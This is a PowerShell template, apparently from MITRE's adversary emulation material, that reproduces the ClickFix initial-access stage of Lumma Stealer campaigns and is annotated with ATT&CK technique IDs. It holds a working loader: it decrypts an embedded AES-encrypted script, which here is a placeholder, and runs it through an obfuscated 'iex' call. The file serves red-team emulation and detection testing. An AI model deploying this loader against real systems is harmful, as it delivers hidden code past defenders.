# PowerShell script executed as part of the ClickFix initial access chain for Protections Scenario.
# Decrypts and executes an embedded AES-256-CBC encrypted PowerShell script payload
# This template will also have its function names and variable names obfuscated
# by the packager.ps1 script.
# 
# MITRE ATT&CK techniques:
#   - T1059.001: Command and Scripting Interpreter: PowerShell
#   - T1140: Deobfuscate/Decode Files or Information
#   - T1027: Obfuscated Files or Information
#   - T1027.010: Obfuscated Files or Information: Command Obfuscation
#   - T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
#
# CTI references:
#   - https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha

# Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

# Helper function to turn single hex string into list of 0xFF-formatted strings
function StringToHex_func($toconvert_var) {
    return -split($toconvert_var -replace '..', '0x$& ')
}

# Decrypt embedded runner script
# T1140: Deobfuscate/Decode Files or Information
$ciphertext_var = StringToHex_func('{CIPHERTEXT_HEX_PLACEHOLDER}');
$aes_var = [System.Security.Cryptography.Aes]::Create();
$aes_var.key = StringToHex_func('{KEY_HEX_PLACEHOLDER}');
$aes_var.iv = StringToHex_func('{IV_HEX_PLACEHOLDER}');
$aes_decryptor_var = $aes_var.CreateDecryptor();
$decrypted_var = $aes_decryptor_var.TransformFinalBlock($ciphertext_var, 0, $ciphertext_var.Length);
$plaintext_var = [System.Text.Encoding]::Utf8.GetString($decrypted_var);
$aes_decryptor_var.Dispose();

# & iex [runner script contents]
# T1027.010: Obfuscated Files or Information: Command Obfuscation
& $plaintext_var.SubString(0, 3) $plaintext_var.SubString(3);